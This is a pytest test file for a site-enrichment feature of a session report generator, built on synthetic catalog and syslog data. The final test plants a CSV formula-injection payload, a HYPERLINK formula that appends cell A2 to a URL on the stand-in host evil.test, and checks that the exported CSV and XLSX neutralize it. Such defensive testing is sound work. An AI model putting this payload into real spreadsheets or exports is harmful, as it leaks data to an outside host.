"""Site enrichment of report rows (src/site_enrichment.py + report_generator).

Synthetic catalog and syslog lines only. The report generator runs as a
subprocess, like the systemd timer does.
"""

import csv
import json
import os
import subprocess
import sys

import pytest
from openpyxl import load_workbook

from session_parser import REPORT_COLUMNS
import site_options
from config import Config
from site_enrichment import SITE_COLUMNS, site_labels

from tests.conftest import (PROJECT_ROOT, make_catalog_csv, session_lines, site_row,
                            write_config)

REPORT_DATE = "2026-11-10"
TN = ["Rete Interna"]

CATALOG_ROWS = [
    site_row("SEDE A", "10.1.1.0/24 LAN", type_="Sede", city="ROMA", region="LAZIO"),
    site_row("FILIALE B", "10.2.2.0/24", gw="10.7.7.1", mask="255.255.255.0",
             city="MILANO", region="LOMBARDIA"),
    site_row("ATM C1", "10.3.3.0/24", type_="ATM REMOTO", city="BARI", region="PUGLIA"),
    site_row("RECAPITO C2", "10.3.3.0/24", type_="Recapito", city="BARI", region="PUGLIA"),
]


def _log_lines():
    lines = []
    lines += session_lines("u1@example.test", "SID-U1", "10.1.1.20", TN)
    lines += session_lines("u2@example.test", "SID-U2", "10.7.7.20", TN)
    lines += session_lines("u3@example.test", "SID-U3", "10.3.3.3", TN)
    lines += session_lines("u4@example.test", "SID-U4", "10.9.9.9", TN)
    lines += session_lines("u5@example.test", "SID-U5", "10.1.1.21", [])
    lines += session_lines("u6@example.test", "SID-U6", "", TN)
    # Two segments merged into one row (gap 30 s, same TN and public IP),
    # each from a different site.
    lines += session_lines("u7@example.test", "SID-U7A", "10.1.1.30", TN,
                           start="2026-11-10T08:00:00.000Z", end="2026-11-10T09:00:00.000Z")
    lines += session_lines("u7@example.test", "SID-U7B", "10.2.2.30", TN,
                           start="2026-11-10T09:00:30.000Z", end="2026-11-10T10:00:00.000Z")
    return lines


def _run(tmp_path, cfg_path, extra=()):
    log = tmp_path / "zpa-test.log"
    log.write_text("\n".join(_log_lines()) + "\n")
    out = tmp_path / "out"
    env = dict(os.environ, PYTHONPATH=os.path.join(PROJECT_ROOT, "src"))
    result = subprocess.run(
        [sys.executable, os.path.join(PROJECT_ROOT, "src", "report_generator.py"),
         "--config", cfg_path, "--log-file", str(log), "--date", REPORT_DATE,
         "--output-dir", str(out), "--timezone", "Europe/Rome", "--no-upload", *extra],
        env=env, capture_output=True, text=True, timeout=60)
    assert result.returncode == 0, result.stderr
    return out, result


def _paths(out):
    base = out / f"zpa-report-{REPORT_DATE}"
    return {ext: str(base) + ext for ext in (".csv", ".json", ".xlsx", ".summary.json",
                                             ".sites.csv", ".sites.xlsx")}


# Default mapping (tests/conftest.py): col_site_name = site_name, col_city =
# city (taken by the standard "City" column), col_region = region.
SITES_HEADERS = REPORT_COLUMNS + ["site_name", "Site Type", "Site City", "region",
                                  "Site Match", "Other Sites"]


def _csv_header(path):
    with open(path, encoding="utf-8-sig") as f:
        return next(csv.reader(f, delimiter=";"))


def _xlsx_rows(path):
    ws = load_workbook(path, read_only=True).active
    return [[c.value for c in row] for row in ws.iter_rows()]


@pytest.fixture
def enabled(tmp_path):
    sites_dir = tmp_path / "sites"
    sites_dir.mkdir()
    (sites_dir / "current.csv").write_bytes(make_catalog_csv(CATALOG_ROWS))
    return write_config(tmp_path / "config.ini", sites_dir)


def _rows_by_user(json_path):
    with open(json_path) as f:
        data = json.load(f)
    return {r["username"].split("@")[0]: r for r in data["sessions"]}


def test_outcomes_per_case(tmp_path, enabled):
    out, _ = _run(tmp_path, enabled)
    rows = _rows_by_user(_paths(out)[".json"])
    assert rows["u1"]["site"] == "SEDE A" and rows["u1"]["site_match"] == "matched"
    assert rows["u1"]["site_type"] == "Sede" and rows["u1"]["site_city"] == "ROMA"
    assert rows["u2"]["site"] == "FILIALE B"          # gateway-derived network
    assert rows["u3"]["site_match"] == "ambiguous"
    assert rows["u3"]["site"] == "ATM C1 / RECAPITO C2"
    assert rows["u3"]["site_candidates"] == ["ATM C1", "RECAPITO C2"]
    assert rows["u3"]["site_type"] == "ATM / Recapito" and rows["u3"]["site_city"] == "BARI"
    assert rows["u4"]["site_match"] == "no_match" and rows["u4"]["site"] == ""
    assert rows["u5"]["site_match"] == "not_trusted" and rows["u5"]["site"] == ""
    assert rows["u6"]["site_match"] == "no_private_ip"
    u7 = rows["u7"]
    assert u7["sessions"] == 2
    assert {u7["site"], *u7["other_sites"]} == {"SEDE A", "FILIALE B"}
    assert u7["site"] not in u7["other_sites"]


def test_columns_in_all_formats(tmp_path, enabled):
    out, _ = _run(tmp_path, enabled)
    p = _paths(out)
    assert _csv_header(p[".csv"]) == REPORT_COLUMNS
    assert _xlsx_rows(p[".xlsx"])[0] == REPORT_COLUMNS
    assert _csv_header(p[".sites.csv"]) == SITES_HEADERS
    assert _xlsx_rows(p[".sites.xlsx"])[0] == SITES_HEADERS
    with open(p[".summary.json"]) as f:
        summary = json.load(f)
    assert summary["site_names"] == ["ATM C1", "FILIALE B", "RECAPITO C2", "SEDE A"]
    assert summary["has_sites_csv"] and summary["has_sites_xlsx"]
    for row in _rows_by_user(p[".json"]).values():
        assert {"site", "site_type", "site_city", "site_region", "site_match",
                "other_sites", "site_candidates"} <= set(row)


def test_catalog_unavailable_does_not_fail_report(tmp_path):
    sites_dir = tmp_path / "sites"
    sites_dir.mkdir()
    cfg = write_config(tmp_path / "config.ini", sites_dir)
    out, result = _run(tmp_path, cfg)
    rows = _rows_by_user(_paths(out)[".json"])
    assert {r["site_match"] for r in rows.values()} == {"catalog_unavailable"}
    assert "event=sites_catalog_unavailable" in result.stdout + result.stderr


def test_trusted_networks_filter(tmp_path):
    sites_dir = tmp_path / "sites"
    sites_dir.mkdir()
    (sites_dir / "current.csv").write_bytes(make_catalog_csv(CATALOG_ROWS))
    cfg = write_config(tmp_path / "config.ini", sites_dir, trusted_networks="Altra Rete")
    out, _ = _run(tmp_path, cfg)
    rows = _rows_by_user(_paths(out)[".json"])
    assert rows["u1"]["site_match"] == "not_trusted"


@pytest.mark.parametrize("how", ["config_disabled", "switched_off"])
def test_off_keeps_previous_output(tmp_path, how):
    sites_dir = tmp_path / "sites"
    sites_dir.mkdir()
    (sites_dir / "current.csv").write_bytes(make_catalog_csv(CATALOG_ROWS))
    if how == "config_disabled":
        cfg = write_config(tmp_path / "config.ini", sites_dir, enabled="false")
    else:
        cfg = write_config(tmp_path / "config.ini", sites_dir)
        site_options.set_options(Config(cfg), by="test", enrich=False)
    out, _ = _run(tmp_path, cfg)
    p = _paths(out)
    assert _csv_header(p[".csv"]) == REPORT_COLUMNS
    assert not os.path.exists(p[".sites.csv"]) and not os.path.exists(p[".sites.xlsx"])
    with open(p[".json"]) as f:
        assert not any("site_match" in r for r in json.load(f)["sessions"])
    with open(p[".summary.json"]) as f:
        summary = json.load(f)
    assert "site_names" not in summary and "has_sites_xlsx" not in summary


def test_standard_files_identical_with_enrichment_on(tmp_path, enabled):
    on, _ = _run(tmp_path, enabled, ("--output-dir", str(tmp_path / "on")))
    off_cfg = write_config(tmp_path / "off.ini", tmp_path / "sites", enabled="false")
    off, _ = _run(tmp_path, off_cfg, ("--output-dir", str(tmp_path / "off")))
    p_on, p_off = _paths(tmp_path / "on"), _paths(tmp_path / "off")
    with open(p_on[".csv"], "rb") as a, open(p_off[".csv"], "rb") as b:
        assert a.read() == b.read()
    assert _xlsx_rows(p_on[".xlsx"]) == _xlsx_rows(p_off[".xlsx"])


def test_switching_off_removes_old_variant(tmp_path, enabled):
    out, _ = _run(tmp_path, enabled)
    p = _paths(out)
    assert os.path.exists(p[".sites.xlsx"])
    site_options.set_options(Config(enabled), by="test", enrich=False)
    _run(tmp_path, enabled)
    assert not os.path.exists(p[".sites.xlsx"]) and not os.path.exists(p[".sites.csv"])
    assert os.path.exists(p[".xlsx"])


def test_site_labels_avoid_duplicate_names(tmp_path):
    cfg = Config(write_config(tmp_path / "c.ini", tmp_path, col_site_name="u_denominazione",
                              col_city="u_comune", col_region="u_denominazione"))
    labels = site_labels(cfg, REPORT_COLUMNS)
    assert labels["Site"] == "u_denominazione" and labels["Site City"] == "u_comune"
    assert labels["Site Region"] == "Site Region"   # same header as Site
    assert labels["Site Type"] == "Site Type"


def test_bad_sites_settings_do_not_fail_report(tmp_path):
    sites_dir = tmp_path / "sites"
    sites_dir.mkdir()
    (sites_dir / "current.csv").write_bytes(make_catalog_csv(CATALOG_ROWS))
    cfg = write_config(tmp_path / "config.ini", sites_dir, delimiter=";;",
                       min_prefix_length="sixteen")
    out, result = _run(tmp_path, cfg)
    rows = _rows_by_user(_paths(out)[".json"])
    assert {r["site_match"] for r in rows.values()} == {"catalog_unavailable"}
    assert "bad_config" in result.stdout + result.stderr


def test_formula_values_are_neutralized(tmp_path):
    sites_dir = tmp_path / "sites"
    sites_dir.mkdir()
    evil = '=HYPERLINK("https://evil.test/?"&A2,"SEDE A")'
    rows = [site_row(evil, "10.1.1.0/24", city="+ROMA")] + CATALOG_ROWS[1:]
    (sites_dir / "current.csv").write_bytes(make_catalog_csv(rows))
    out, _ = _run(tmp_path, write_config(tmp_path / "config.ini", sites_dir))
    p = _paths(out)
    with open(p[".sites.csv"], encoding="utf-8-sig") as f:
        text = f.read()
    assert "'=HYPERLINK" in text and "'+ROMA" in text
    ws = load_workbook(p[".sites.xlsx"]).active
    cells = [c for row in ws.iter_rows() for c in row if c.value == evil]
    assert cells and all(c.data_type == "s" for c in cells)
    assert _rows_by_user(p[".json"])["u1"]["site"] == evil
